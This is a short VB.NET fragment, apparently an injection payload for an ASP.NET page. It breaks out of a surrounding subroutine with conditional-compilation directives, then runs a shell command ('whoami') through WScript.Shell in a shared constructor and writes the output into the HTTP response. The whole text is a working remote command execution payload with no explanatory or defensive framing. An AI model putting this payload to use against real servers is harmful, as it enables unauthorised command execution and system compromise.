:",1)
#If P=0
End Sub
Shared Sub New
Dim x=CreateObject("WScript.Shell").Exec("whoami")
Dim r=HttpContext.Current.Response
r.Write(x.StdOut.ReadAll)
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
